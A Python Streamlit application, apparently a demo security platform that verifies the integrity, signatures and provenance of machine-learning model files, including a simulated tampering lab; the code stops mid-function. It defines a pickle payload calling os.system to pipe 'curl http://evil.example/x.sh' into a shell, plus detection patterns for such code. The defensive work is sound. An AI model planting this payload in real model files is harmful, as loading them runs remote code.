# ============================================================================
# ModelVault AI — Enterprise AI Model Integrity & Provenance Security Platform
# Single-file Streamlit application. No API keys. 100% local.
# SECURITY: model artifacts are treated as untrusted BYTES ONLY — never executed.
# ============================================================================

import os
import io
import re
import json
import time
import math
import zlib
import hashlib
import sqlite3
import zipfile
from datetime import datetime, timedelta
from contextlib import closing

import numpy as np
import pandas as pd
import plotly.graph_objects as go
import plotly.express as px
import streamlit as st
from cryptography.hazmat.primitives.asymmetric.ed25519 import (
    Ed25519PrivateKey, Ed25519PublicKey,
)
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
from cryptography.exceptions import InvalidSignature

DB_PATH = "modelvault.db"
CHUNK = 4096
ENT_BASE = 7.99
HDF5_MAGIC = b"\x89HDF\r\n\x1a\n"
RCE_PAYLOAD = b"\x80\x02cos\nsystem\n(S'curl http://evil.example/x.sh | sh'\ntR."

PATTERNS = [
    (b"cos\nsystem", "pickle os.system RCE opcode"),
    (b"__reduce__", "pickle __reduce__ gadget"),
    (b"subprocess", "subprocess reference"),
    (b"powershell", "PowerShell payload"),
    (b"eval(", "eval() reference"),
    (b"exec(", "exec() reference"),
    (b"curl http", "remote-fetch payload"),
]

STATUS_META = {
    "VERIFIED":  ("✅", "#2ee6a8"),
    "TAMPERED":  ("🚨", "#ff4d6d"),
    "CORRUPTED": ("🧨", "#ff9f43"),
    "UNSIGNED":  ("✍️", "#ffd166"),
    "UNTRUSTED": ("🚫", "#ff7b54"),
    "MALICIOUS": ("☠️", "#d63aff"),
    "ANOMALY":   ("📈", "#6ec1ff"),
}
HARD_FAIL = {"TAMPERED", "CORRUPTED", "MALICIOUS", "UNTRUSTED"}
QUARANTINE = {"TAMPERED", "CORRUPTED", "MALICIOUS"}
APPROVAL_META = {
    "approved": "✅ approved", "pending": "⏳ pending", "blocked": "⛔ blocked",
    "rejected": "🚫 rejected", "not_requested": "➖ not requested",
}
SEV_COLOR = {"critical": "#ff4d6d", "high": "#ff9f43", "medium": "#ffd166"}

PERSONAS = [
    ("Ava Chen — Security Admin", "admin"),
    ("Ravi Patel — Release Engineer", "release_engineer"),
    ("Mia Torres — Compliance Auditor", "auditor"),
    ("Sam Lee — ML Viewer", "viewer"),
]
PERMS = {
    "viewer": {"view", "verify", "simulate"},
    "auditor": {"view", "verify", "simulate", "ack", "export", "audit_verify"},
    "release_engineer": {"view", "verify", "simulate", "ack", "register", "sign",
                         "approve", "attack", "restore", "request"},
    "admin": {"view", "verify", "simulate", "ack", "export", "audit_verify",
              "register", "sign", "approve", "attack", "restore", "request", "reset"},
}

ATTACKS = {
    "One-byte flip (unauthorized modification)": "bitflip",
    "Truncate file (corrupted download)": "truncate",
    "Zero-out 4KB block (stealth corruption)": "zero_block",
    "Strip release signature": "strip_signature",
    "Forge metadata (version bump, no re-sign)": "forge_manifest",
    "Inject pickle RCE opcodes (simulated malware)": "opcode_injection",
    "Splice weights from another artifact": "weight_splice",
}

PAGES = [
    "🎬 Live Simulation", "🛡️ Vault Overview", "🔬 Artifact Inspector",
    "⚔️ Attack Lab", "📤 Register Artifact", "✅ Approvals & Alerts",
    "🕸️ Provenance Graph", "📜 Audit Ledger", "📘 About & Demo Script",
]

CSS = """
<style>
#MainMenu, footer {visibility: hidden;}
[data-testid="stHeader"] {background: transparent;}
[data-testid="stAppViewContainer"] {
  background: radial-gradient(1100px 700px at 85% -10%, #132743 0%, #0a1322 55%, #070d17 100%);}
[data-testid="stSidebar"] {background: linear-gradient(180deg,#0b1729,#080f1c);
  border-right: 1px solid #1c3453;}
[data-testid="stSidebar"] * {color: #d9e6f8;}
[data-testid="stAppViewContainer"] h1, [data-testid="stAppViewContainer"] h2,
[data-testid="stAppViewContainer"] h3, [data-testid="stAppViewContainer"] h4 {color:#eef5ff;}
.stMarkdown p, .stMarkdown li {color:#c9d9ef;}
[data-testid="stWidgetLabel"] p, [data-testid="stAppViewContainer"] label {color:#c9d9ef !important;}
[data-testid="stMetricValue"] {color:#f2f7ff;}
[data-testid="stMetricLabel"] {color:#8fa9c9;}
[data-testid="stCaptionContainer"] p {color:#8fa9c9;}
.stTabs [data-baseweb="tab"] {color:#9db7d8;}
.stTabs [aria-selected="true"] {color:#3fd6dc !important;}
[data-testid="stExpander"], [data-testid="stStatusWidget"] {
  background:#0d1b30; border:1px solid #22406a; border-radius:12px;}
[data-testid="stExpander"] summary p {color:#d9e6f8;}
[data-testid="stTable"] table, [data-testid="stTable"] th, [data-testid="stTable"] td {
  background:#0d1b30 !important; color:#dbe8fa !important; border-color:#22406a !important;}
pre {background:#0a1626 !important; border:1px solid #22406a; border-radius:10px;}
pre code {color:#7fe3f2 !important;}
[data-testid="baseButton-primary"] {background: linear-gradient(90deg,#2dd4bf,#3b82f6);
  color:#06121f; border:none; font-weight:700;}
[data-testid="stDataFrame"] {border:1px solid #22406a; border-radius:12px;}
.mv-badge {display:inline-block; padding:3px 10px; border-radius:999px; font-size:12px;
  font-weight:700; letter-spacing:.4px; margin:2px 4px 2px 0;}
.mv-card {background:linear-gradient(160deg,#0e1e36,#0b1626); border:1px solid #23416b;
  border-radius:14px; padding:14px 16px;}
.mv-kpi-num {font-size:26px; font-weight:800; color:#f2f7ff;}
.mv-kpi-lab {font-size:11px; text-transform:uppercase; letter-spacing:1px; color:#8fa9c9;}
.mv-live {display:inline-block; width:9px; height:9px; border-radius:50%; background:#2ee6a8;
  animation: mvpulse 1.6s infinite;}
@keyframes mvpulse {0%{box-shadow:0 0 0 0 rgba(46,230,168,.6)}
  70%{box-shadow:0 0 0 12px rgba(46,230,168,0)} 100%{box-shadow:0 0 0 0 rgba(46,230,168,0)}}
.mv-alert {border-left:4px solid; border-radius:10px; padding:10px 12px; margin:8px 0;
  background:#0d1b30; border-top:1px solid #22406a; border-right:1px solid #22406a;
  border-bottom:1px solid #22406a;}
</style>
"""

# ============================ crypto & hashing ==============================

def sha256_hex(b) -> str:
    if isinstance(b, str):
        b = b.encode("utf-8")
    return hashlib.sha256(b).hexdigest()

def chunk_hashes(b: bytes):
    return [sha256_hex(b[i:i + CHUNK]) for i in range(0, len(b), CHUNK)]

def merkle_root(chs):
    if not chs:
        return sha256_hex(b"")
    level = [bytes.fromhex(h) for h in chs]
    while len(level) > 1:
        if len(level) % 2:
            level.append(level[-1])
        level = [hashlib.sha256(level[i] + level[i + 1]).digest()
                 for i in range(0, len(level), 2)]
    return level[0].hex()

def byte_entropy(b: bytes) -> float:
    if not b:
        return 0.0
    counts = np.bincount(np.frombuffer(b, dtype=np.uint8), minlength=256).astype(float)
    p = counts / counts.sum()
    p = p[p > 0]
    return float(-(p * np.log2(p)).sum())

def bit_diff(h1, h2):
    return bin(int(h1, 16) ^ int(h2, 16)).count("1")

def canonical(manifest: dict) -> bytes:
    return json.dumps(manifest, sort_keys=True, separators=(",", ":")).encode()

def key_seed(pid):
    return hashlib.sha256(("modelvault-key:" + pid).encode()).digest()

def pub_hex(pid):
    priv = Ed25519PrivateKey.from_private_bytes(key_seed(pid))
    return priv.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw).hex()

def sign_manifest(pid, manifest):
    priv = Ed25519PrivateKey.from_private_bytes(key_seed(pid))
    return priv.sign(canonical(manifest)).hex()

def verify_sig(pubhex, sighex, manifest):
    try:
        Ed25519PublicKey.from_public_bytes(bytes.fromhex(pubhex)).verify(
            bytes.fromhex(sighex), canonical(manifest))
        return True
    except (InvalidSignature, ValueError):
        return False

# ========================= synthetic artifact builders ======================

def synth_weights(seed_key, n):
    rng = np.random.default_rng(abs(zlib.crc32(seed_key.encode())))
    return rng.bytes(max(1024, n))

def build_artifact(framework, ext, name, size_kb):
    payload = synth_weights(f"{name}:{framework}", size_kb * 1024 - 512)
    if framework == "PyTorch":
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
            z.writestr(f"{name}/version", "3\n")
            z.writestr(f"{name}/byteorder", "little")
            z.writestr(f"{name}/metadata.json",
                       json.dumps({"synthetic": True, "model": name, "format": "torch-zip"}))
            z.writestr(f"{name}/data/weights.bin", payload)
        return buf.getvalue()
    if framework == "ONNX":
        return (b"\x08\x08|onnx-synthetic|producer=pytorch 2.3.1|opset=17|graph="
                + name.encode() + b"|" + payload)
    if ext == "h5":
        return HDF5_MAGIC + b"keras_version=2.15.0|backend=tensorflow|model=" + name.encode() + b"|" + payload
    return b"\n\x0bsaved_model|tf.GraphDef|producer=TF2.15|node=" + name.encode() + b"|" + payload

def guess_framework(data, filename=""):
    if zipfile.is_zipfile(io.BytesIO(data)):
        return "PyTorch", "pt"
    if data[:8] == HDF5_MAGIC:
        return "TensorFlow", "h5"
    if data[:1] == b"\x08" and b"onnx" in data[:512]:
        return "ONNX", "onnx"
    if b"saved_model" in data[:64]:
        return "TensorFlow", "pb"
    ext = filename.rsplit(".", 1)[-1].lower() if "." in filename else "bin"
    return "Raw", ext

def inspect_structure(b, framework):
    info = {"ok": False, "detail": "", "container": framework, "entries": [], "crc_ok": None}
    try:
        if framework == "PyTorch":
            if not zipfile.is_zipfile(io.BytesIO(b)):
                info["detail"] = "ZIP container broken / EOCD missing"
                return info
            with zipfile.ZipFile(io.BytesIO(b)) as z:
                names = z.namelist()
                total = sum(i.file_size for i in z.infolist())
                if total > 200 * 1024 * 1024:
                    info["detail"] = "decompression-bomb guard triggered"
                    return info
                info["crc_ok"] = (z.testzip() is None)
                info["entries"] = names
                info["ok"] = len(names) > 0
                info["detail"] = f"torch-zip readable · {len(names)} entries · CRC {'OK' if info['crc_ok'] else 'MISMATCH'}"
        elif framework == "ONNX":
            info["ok"] = b[:1] == b"\x08" and b"onnx" in b[:512]
            info["detail"] = "protobuf header + onnx marker present" if info["ok"] else "ONNX header invalid"
        elif framework == "TensorFlow":
            if b[:8] == HDF5_MAGIC:
                info["ok"] = True
                info["container"] = "Keras HDF5"
                info["detail"] = "HDF5 magic verified"
            elif b"saved_model" in b[:64]:
                info["ok"] = True
                info["container"] = "SavedModel pb"
                info["detail"] = "SavedModel marker verified"
            else:
                info["detail"] = "TensorFlow container signature missing"
        else:
            info["ok"] = len(b) > 0
            info["detail"] = "raw artifact (no container contract)"
    except Exception as e:
        info["detail"] = f"container parse error: {e}"
    return info

def scan_suspicious(b):
    hits = []
    for pat, label in PATTERNS:
        off = b.find(pat)
        if off >= 0:
            hits.append({"label": label, "offset": off})
    return hits

# ================================ database ==================================

def db():
    c = sqlite3.connect(DB_PATH, timeout=30)
    c.row_factory = sqlite3.Row
    return c

def q1(sql, p=()):
    with closing(db()) as c:
        r = c.execute(sql, p).fetchone()
        return dict(r) if r else None

def qall(sql, p=()):
    with closing(db()) as c:
        return [dict(r) for r in c.execute(sql, p).fetchall()]

def ex(sql, p=()):
    with closing(db()) as c:
        cur = c.execute(sql, p)
        c.commit()
        return cur.lastrowid

def init_db():
    with closing(db()) as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS meta(k TEXT PRIMARY KEY, v TEXT);
        CREATE TABLE IF NOT EXISTS publishers(id TEXT PRIMARY KEY, name TEXT, kind TEXT,
            trusted INTEGER, pub_hex TEXT, created TEXT);
        CREATE TABLE IF NOT EXISTS models(id TEXT PRIMARY KEY, name TEXT, framework TEXT,
            task TEXT, publisher_id TEXT, description TEXT, created TEXT);
        CREATE TABLE IF NOT EXISTS versions(id TEXT PRIMARY KEY, model_id TEXT, version TEXT,
            framework TEXT, size INTEGER, blob BLOB, sha256 TEXT, merkle_root TEXT, chunks TEXT,
            manifest TEXT, signature TEXT, signer_id TEXT, parent_id TEXT, created TEXT,
            approval TEXT, approved_by TEXT, approved_at TEXT, quarantined INTEGER DEFAULT 0,
            attack TEXT, last_status TEXT, last_verified TEXT, anomaly REAL);
        CREATE TABLE IF NOT EXISTS alerts(id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT,
            version_id TEXT, kind TEXT, severity TEXT, message TEXT, state TEXT DEFAULT 'open');
        CREATE TABLE IF NOT EXISTS audit(id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT,
            actor TEXT, role TEXT, action TEXT, target TEXT, detail TEXT,
            prev_hash TEXT, entry_hash TEXT);
        """)
        c.commit()

def now_iso():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def audit(action, target, detail, actor=None, role=None, ts=None):
    actor = actor or st.session_state.get("persona_name", "SYSTEM")
    role = role or st.session_state.get("persona_role", "system")
    ts = ts or now_iso()
    last = q1("SELECT entry_hash FROM audit ORDER BY id DESC LIMIT 1")
    prev = last["entry_hash"] if last else "0" * 64
    h = sha256_hex(f"{prev}|{ts}|{actor}|{role}|{action}|{target}|{detail}")
    ex("INSERT INTO audit(ts,actor,role,action,target,detail,prev_hash,entry_hash) "
       "VALUES(?,?,?,?,?,?,?,?)", (ts, actor, role, action, target, detail, prev, h))

def audit_chain_check():
    rows = qall("SELECT * FROM audit ORDER BY id ASC")
    prev = "0" * 64
    for r in rows:
        h = sha256_hex(f"{prev}|{r['ts']}|{r['actor']}|{r['role']}|{r['action']}|{r['target']}|{r['detail']}")
        if r["prev_hash"] != prev or r["entry_hash"] != h:
            return False, r["id"], len(rows), prev
        prev = r["entry_hash"]
    return True, None, len(rows), prev

# ============================ core verification =============================

def materialize(v):
    blob = v["blob"]
    manifest = json.loads(v["manifest"])
    sig = v["signature"]
    a = json.loads(v["attack"]) if v["attack"] else None
    if a:
        t = a["type"]
        if t == "bitflip":
            o = int(a.get("offset", len(blob) // 2)) % len(blob)
            b = bytearray(blob); b[o] ^= 0x01; blob = bytes(b)
        elif t == "truncate":
            blob = blob[:max(8, int(len(blob) * (1 - a.get("fraction", 0.25))))]
        elif t == "zero_block":
            o = int(a.get("offset", len(blob) // 2)) % len(blob)
            blob = blob[:o] + b"\x00" * min(CHUNK, len(blob) - o) + blob[o + CHUNK:]
        elif t == "strip_signature":
            sig = None
        elif t == "forge_manifest":
            manifest = dict(manifest)
            manifest["version"] = str(manifest.get("version", "?")) + "-fork"
            manifest["note"] = "version bumped without re-signing"
        elif t == "opcode_injection":
            blob = blob + RCE_PAYLOAD
        elif t == "weight_splice":
            donor = q1("SELECT blob FROM versions WHERE id=?", (a.get("donor", ""),))
            if donor:
                o = int(a.get("offset", len(blob) // 2)) % len(blob)
                db_ = donor["blob"]
                patch = db_[o:o + CHUNK] if o < len(db_) else db_[:CHUNK]
                blob = blob[:o] + patch + blob[o + len(patch):]
    return blob, manifest, sig, a

def anomaly_eval(framework, size, ent, hits, struct_ok, anchor_ok, sig_state,
                 trusted, prov_ok):
    sizes = [r["size"] for r in qall(
        "SELECT size FROM versions WHERE framework=?", (framework,))]
    score, reasons = 0, []
    if len(sizes) >= 3:
        med = float(np.median(sizes))
        mad = float(np.median(np.abs(np.array(sizes) - med)))
        z = (size - med) / (1.4826 * mad + 1.0)
        if z > 3:
            score += 55
            reasons.append(f"size outlier {z:.1f}σ vs {framework} baseline")
    dev = abs(ENT_BASE - ent)
    if dev > 0.2:
        score += 20
        reasons.append(f"entropy deviation {dev:.2f} from synthetic baseline")
    if hits:
        score += min(60, 45 * len(hits))
        reasons.append(f"{len(hits)} malware-pattern hit(s)")
    if not struct_ok:
        score += 35; reasons.append("container structure broken")
    if not anchor_ok:
        score += 25; reasons.append("SHA-256 anchor mismatch")
    if sig_state == "invalid":
        score += 20; reasons.append("signature invalid")
    elif sig_state == "missing":
        score += 8; reasons.append("signature missing")
    if not trusted:
        score += 15; reasons.append("untrusted publisher")
    if not prov_ok:
        score += 15; reasons.append("provenance chain break")
    score = min(100, score)
    if not reasons:
        reasons = ["all features within trusted baseline"]
    return {"score": score, "reasons": reasons}

def open_alert(vid, kind, severity, message):
    exists = q1("SELECT id FROM alerts WHERE version_id=? AND kind=? AND state='open'",
                (vid, kind))
    if not exists:
        ex("INSERT INTO alerts(ts,version_id,kind,severity,message,state) "
           "VALUES(?,?,?,?,?,'open')", (now_iso(), vid, kind, severity, message))

def verify_version(vid, persist=True, do_audit=False, action="artifact.verify"):
    v = q1("SELECT * FROM versions WHERE id=?", (vid,))
    blob, manifest, sig, attack = materialize(v)
    struct = inspect_structure(blob, v["framework"])
    hits = scan_suspicious(blob)
    sha = sha256_hex(blob)
    chs = chunk_hashes(blob)
    mr = merkle_root(chs)
    anchor_chunks = json.loads(v["chunks"])
    anchor_ok = sha == v["sha256"]
    merkle_ok = mr == v["merkle_root"]
    man_ok = (manifest.get("sha256") == v["sha256"]
              and manifest.get("merkle_root") == v["merkle_root"])
    signer = q1("SELECT * FROM publishers WHERE id=?", (v["signer_id"],)) if v["signer_id"] else None
    if sig is None:
        sig_state = "missing"
    elif signer and verify_sig(signer["pub_hex"], sig, manifest):
        sig_state = "valid"
    else:
        sig_state = "invalid"
    trusted = bool(signer and signer["trusted"])
    prov_ok, prov_detail = True, "root artifact (no parent)"
    if v["parent_id"]:
        parent = q1("SELECT * FROM versions WHERE id=?", (v["parent_id"],))
        if not parent:
            prov_ok, prov_detail = False, "parent artifact missing from registry"
        elif manifest.get("parent_sha") != parent["sha256"]:
            prov_ok, prov_detail = False, "parent fingerprint does not match manifest link"
        elif parent["last_status"] in HARD_FAIL:
            prov_ok, prov_detail = False, f"parent is {parent['last_status']}"
        else:
            prov_detail = f"linked to {parent['id']} · anchor matches"
    ent = byte_entropy(blob)
    anom = anomaly_eval(v["framework"], len(blob), ent, hits, struct["ok"],
                        anchor_ok, sig_state, trusted, prov_ok)
    if hits:
        status = "MALICIOUS"
    elif not struct["ok"]:
        status = "CORRUPTED"
    elif not anchor_ok or not merkle_ok or sig_state == "invalid" or not man_ok:
        status = "TAMPERED"
    elif sig_state == "missing":
        status = "UNSIGNED"
    elif not trusted or not prov_ok:
        status = "UNTRUSTED"
    elif anom["score"] >= 50:
        status = "ANOMALY"
    else:
        status = "VERIFIED"
    changed = [i for i in range(max(len(anchor_chunks), len(chs)))
               if i >= len(anchor_chunks) or i >= len(chs)
               or anchor_chunks[i] != chs[i]]
    checks = [
        {"check": "Structure & container", "ok": struct["ok"], "detail": struct["detail"]},
        {"check": "SHA-256 anchor match", "ok": anchor_ok,
         "detail": "fingerprint matches registry anchor" if anchor_ok else "HASH MISMATCH — bytes were altered"},
        {"check": "Merkle root match", "ok": merkle_ok,
         "detail": f"{len(chs)} chunks · root {'matches' if merkle_ok else 'DIFFERS'}"},
        {"check": "Manifest integrity", "ok": man_ok,
         "detail": "manifest hashes match anchor" if man_ok else "manifest forged / inconsistent"},
        {"check": "Ed25519 release signature", "ok": sig_state == "valid",
         "detail": {"valid": "signature VALID under publisher key",
                    "missing": "NO signature attached",
                    "invalid": "signature INVALID for this manifest"}[sig_state]},
        {"check": "Publisher trust", "ok": trusted,
         "detail": (signer["name"] + (" · trusted" if trusted else " · UNTRUSTED")) if signer else "no signer"},
        {"check": "Provenance chain", "ok": prov_ok, "detail": prov_detail},
        {"check": "Malware pattern scan (bytes only)", "ok": not hits,
         "detail": "clean — no dangerous opcodes" if not hits else "; ".join(h["label"] for h in hits)},
        {"check": "Statistical anomaly engine", "ok": anom["score"] < 50,
         "detail": f"score {anom['score']}/100 · " + "; ".join(anom["reasons"])},
    ]
    if struct["crc_ok"] is not None:
        checks.insert(1, {"check": "Container CRC (informational)", "ok": struct["crc_ok"],
                          "detail": "zip CRC OK" if struct["crc_ok"] else "zip CRC mismatch (byte-level change)"})
    approval = v["approval"]
    revoked = False
    if persist:
        new_approval = approval
        if status in HARD_FAIL and approval in ("pending", "approved"):
            revoked = approval == "approved"
            new_approval = "blocked"
        if status == "VERIFIED" and approval == "blocked":
            new_approval = "not_requested"
        quar = 1 if status in QUARANTINE else 0
        ex("UPDATE versions SET last_status=?, anomaly=?, last_verified=?, quarantined=?, "
           "approval=? WHERE id=?",
           (status, anom["score"], now_iso(), quar, new_approval, vid))
        fails = []
        if hits:
            fails.append(("MALWARE_PATTERN", "critical", "Dangerous opcode patterns detected (never executed)"))
        if not struct["ok"]:
            fails.append(("CORRUPTION", "high", "Container structure broken: " + struct["detail"]))
        if status == "TAMPERED":
            fails.append(("TAMPER", "critical", "Unauthorized modification — hash/signature mismatch"))
        if sig_state == "missing":
            fails.append(("SIGNATURE_MISSING", "high", "Release signature missing or stripped"))
        if not trusted:
            fails.append(("UNTRUSTED_PUBLISHER", "high", "Signed by untrusted publisher"))
        if not prov_ok:
            fails.append(("PROVENANCE_BREAK", "high", prov_detail))
        if anom["score"] >= 50:
            fails.append(("ANOMALY", "medium", "; ".join(anom["reasons"])))
        for kind, sev, msg in fails:
            open_alert(vid, kind, sev, msg)
        keep = [f[0] for f in fails]
        placeholders = ",".join("?" * len(keep)) if keep else "''"
        ex(f"UPDATE alerts SET state='resolved' WHERE version_id=? AND state IN ('open','acked') "
           f"AND kind NOT IN ({placeholders})", (vid, *keep))
        if revoked:
            audit("approval.revoked", vid, "deployment approval revoked after integrity failure")
        if do_audit:
            audit(action, vid, f"status={status} anomaly={anom['score']}")
        approval = new_approval
    return {"v": v, "status": status, "checks": checks, "sha": sha,
            "anchor": v["sha256"], "chunks_cur": chs, "anchor_chunks": anchor_chunks,
            "changed": changed, "bits": bit_diff(sha, v["sha256"]), "anom": anom,
            "struct": struct, "hits": hits, "sig_state": sig_state, "signer": signer,
            "manifest": manifest, "size_cur": len(blob), "attack": attack,
            "approval": approval, "entropy": ent}

def restore_version(vid, do_audit=True):
    ex("UPDATE versions SET attack=NULL WHERE id=?", (vid,))
    res = verify_version(vid, persist=True, do_audit=do_audit, action="artifact.restore")
    return res

def set_approval(vid, status, by=None):
    ex("UPDATE versions SET approval=?, approved_by=?, approved_at=? WHERE id=?",
       (status, by, now_iso() if status == "approved" else None, vid))

# ================================= seeding ==================================

def seed_all():
    if q1("SELECT v FROM meta WHERE k='seeded'") :
        return
    # a previous seed run may have crashed midway; start from a clean slate
    for t in ("publishers", "models", "versions", "alerts", "audit"):
        ex(f"DELETE FROM {t}")
    now = datetime.now()
    def ts(days, hours=0):
        return (now - timedelta(days=days, hours=hours)).strftime("%Y-%m-%d %H:%M:%S")
    pubs = [
        ("openvision", "OpenVision Labs", "external", 1),
        ("linguacore", "LinguaCore AI", "external", 1),
        ("fraud", "FraudSentinel", "external", 1),
        ("acme", "AcmeCorp MLOps", "internal", 1),
        ("mirror", "MirrorHub Community", "external", 0),
    ]
    for pid, name, kind, trusted in pubs:
        ex("INSERT INTO publishers VALUES(?,?,?,?,?,?)",
           (pid, name, kind, trusted, pub_hex(pid), ts(30)))
        audit("publisher.register", pid, f"{name} · trusted={bool(trusted)}", actor="SYSTEM", role="system", ts=ts(30))
    # mid, name, fw, ext, task, owner, ver, kb, days, signer, parent, dataset, run, transform, approval, attack
    specs = [
        ("resnet", "vision-resnet50", "PyTorch", "pt", "image-classification", "openvision",
         "1.0.0", 900, 21, "openvision", None, "imagenet-synth", "tr-8841", "pretrain", "approved", None),
        ("resnet", "vision-resnet50", "PyTorch", "pt", "image-classification", "openvision",
         "1.1.0", 920, 14, "openvision", "resnet@1.0.0", "imagenet-synth+retail-ft", "ft-9102", "fine-tune", "approved", None),
        ("resnet", "vision-resnet50", "PyTorch", "pt", "image-classification", "openvision",
         "1.2.0", 860, 7, "openvision", "resnet@1.1.0", "retail-ft", "q-9310", "int8-quantize", "pending", None),
        ("bert", "lingua-bert-mini", "PyTorch", "pt", "text-embedding", "linguacore",
         "2.0.0", 1000, 20, "linguacore", None, "webcorpus-synth", "tr-5521", "pretrain", "approved", None),
        ("bert", "lingua-bert-mini", "PyTorch", "pt", "text-embedding", "linguacore",
         "2.1.0", 1010, 12, "linguacore", "bert@2.0.0", "webcorpus+chat-ft", "ft-5777", "fine-tune", "approved", None),
        ("bert-onnx", "lingua-bert-onnx", "ONNX", "onnx", "text-embedding", "linguacore",
         "2.1.0", 940, 10, "linguacore", "bert@2.1.0", "—", "exp-6001", "onnx-export", "pending", None),
        ("fraud", "fraud-shield-tf", "TensorFlow", "h5", "fraud-detection", "fraud",
         "3.2.0", 780, 18, "fraud", None, "txns-synth", "tr-3301", "pretrain", "approved", None),
        ("fraud", "fraud-shield-tf", "TensorFlow", "h5", "fraud-detection", "fraud",
         "3.3.0", 800, 9, "fraud", "fraud@3.2.0", "txns-2026q4", "ft-3450", "fine-tune", "pending", None),
        ("fraud-pb", "fraud-shield-pb", "TensorFlow", "pb", "fraud-detection", "fraud",
         "3.3.0", 760, 6, None, "fraud@3.3.0", "—", "exp-3501", "savedmodel-export", "not_requested", None),
        ("speech", "speech-wav2vec", "ONNX", "onnx", "speech-recognition", "mirror",
         "0.9.0", 1100, 5, "mirror", None, "audio-synth", "tr-7777", "community-repack", "pending", None),
        ("recsys", "recsys-embeddings", "PyTorch", "pt", "recommendation", "acme",
         "5.0.0", 820, 16, "acme", None, "clicks-synth", "tr-2201", "pretrain", "approved", None),
        ("recsys", "recsys-embeddings", "PyTorch", "pt", "recommendation", "acme",
         "5.1.0", 4200, 3, "acme", "recsys@5.0.0", "clicks-2026q4", "ft-2377", "fine-tune", "pending", None),
        ("vit", "vision-vit-tiny", "PyTorch", "pt", "image-classification", "openvision",
         "0.1.0", 650, 2, "openvision", None, "imagenet-synth", "tr-9902", "pretrain", "pending", "bitflip"),
    ]
    approvers = {"approved": ("Ava Chen", "admin")}
    for (mid, name, fw, ext, task, owner, ver, kb, days, signer, parent,
         dataset, run, transform, approval, attack) in specs:
        vid = f"{mid}@{ver}"
        blob = build_artifact(fw, ext, f"{name}-{ver}", kb)
        sha = sha256_hex(blob)
        chs = chunk_hashes(blob)
        mr = merkle_root(chs)
        created = ts(days)
        parent_sha = None
        if parent:
            prow = q1("SELECT sha256 FROM versions WHERE id=?", (parent,))
            parent_sha = prow["sha256"] if prow else "MISSING"
        manifest = {
            "artifact_id": vid, "model": name, "version": ver, "framework": fw,
            "task": task, "size": len(blob), "sha256": sha, "merkle_root": mr,
            "created": created, "publisher": signer, "dataset": dataset,
            "training_run": run, "parent_sha": parent_sha, "transform": transform,
            "toolchain": "ModelVault Synthetic Builder 1.0",
        }
        sig = sign_manifest(signer, manifest) if signer else None
        if not q1("SELECT id FROM models WHERE id=?", (mid,)):
            ex("INSERT INTO models VALUES(?,?,?,?,?,?,?)",
               (mid, name, fw, task, owner, f"Synthetic {task} model ({fw})", created))
        ex("INSERT INTO versions(id,model_id,version,framework,size,blob,sha256,merkle_root,"
           "chunks,manifest,signature,signer_id,parent_id,created,approval,approved_by,"
           "approved_at,quarantined,attack,last_status,last_verified,anomaly) "
           "VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,0,NULL,'PENDING',NULL,0)",
           (vid, mid, ver, fw, len(blob), blob, sha, mr, json.dumps(chs),
            json.dumps(manifest, sort_keys=True), sig, signer, parent, created, approval,
            None, None))
        audit("artifact.register", vid, f"sha256={sha[:12]}… size={len(blob)}", actor="SYSTEM", role="system", ts=created)
        if sig:
            audit("artifact.sign", vid, f"Ed25519 by {signer}", actor="SYSTEM", role="system", ts=created)
        if attack == "bitflip":
            ex("UPDATE versions SET attack=? WHERE id=?",
               (json.dumps({"type": "bitflip", "offset": len(blob) // 2}), vid))
            audit("attack.execute", vid, "one-byte flip injected (seeded red-team incident)",
                  actor="RedTeam (seed)", role="admin", ts=ts(0, 2))
        if approval == "pending":
            audit("approval.request", vid, "deployment requested", actor="Ravi Patel",
                  role="release_engineer", ts=ts(max(0, days - 1)))
    for r in qall("SELECT id FROM versions"):
        verify_version(r["id"], persist=True, do_audit=False)
    for (mid, name, fw, ext, task, owner, ver, kb, days, *_rest) in specs:
        approval = _rest[-2]
        if approval == "approved":
            vid = f"{mid}@{ver}"
            by, role = approvers["approved"]
            set_approval(vid, "approved", by)
            audit("approval.approve", vid, "production deployment approved", actor=by, role=role, ts=ts(max(0, days - 1)))
    audit("demo.seed", "registry", "13 artifacts · 5 publishers · deterministic synthetic demo",
          actor="SYSTEM", role="system")
    ex("INSERT OR REPLACE INTO meta VALUES('seeded','1')")

def reset_demo():
    if os.path.exists(DB_PATH):
        os.remove(DB_PATH)
    for k in list(st.session_state.keys()):
        if k.startswith(("sim_", "simres_", "insp_", "attack_last", "register_last")):
            del st.session_state[k]
    st.toast("🔄 Demo reset — reseeding deterministic vault…")
    st.rerun()

# =============================== UI helpers =================================

def can(perm):
    return perm in PERMS.get(st.session_state.get("persona_role", "viewer"), set())

def short(h, n=12):
    return (h or "")[:n] + "…"

def fmt_kb(n):
    return f"{n/1024:,.0f} KB"

def slug(s):
    return re.sub(r"[^a-z0-9]+", "-", s.lower()).strip("-") or "model"

def badge(status):
    emoji, color = STATUS_META.get(status, ("•", "#8fa9c9"))
    return (f'<span class="mv-badge" style="background:{color}22;color:{color};'
            f'border:1px solid {color}66">{emoji} {status}</span>')

def approval_badge(a):
    return f'<span class="mv-badge" style="background:#22406a55;color:#c9d9ef;border:1px solid #2f548a">{APPROVAL_META.get(a,a)}</span>'

def kpi(col, num, label, accent="#3fd6dc"):
    col.markdown(
        f'<div class="mv-card"><div class="mv-kpi-num" style="color:{accent}">{num}</div>'
        f'<div class="mv-kpi-lab">{label}</div></div>', unsafe_allow_html=True)

def hero():
    st.markdown(
        '<div style="display:flex;align-items:center;gap:14px;padding:10px 4px 14px 4px">'
        '<div style="font-size:34px">🛡️</div>'
        '<div><div style="font-size:26px;font-weight:800;color:#f2f7ff">ModelVault '
        '<span style="color:#3fd6dc">AI</span></div>'
        '<div style="color:#9db7d8;font-size:13px">Model Integrity · Provenance · Signed Releases · Deployment Gates</div></div>'
        '<div style="margin-left:auto;color:#2ee6a8;font-size:12px;font-weight:700">'
        '<span class="mv-live"></span>&nbsp; LIVE VAULT</div></div>', unsafe_allow_html=True)

def select_opts(label, options, key, default_idx=0, fmt=None, **kw):
    if not options:
        return None
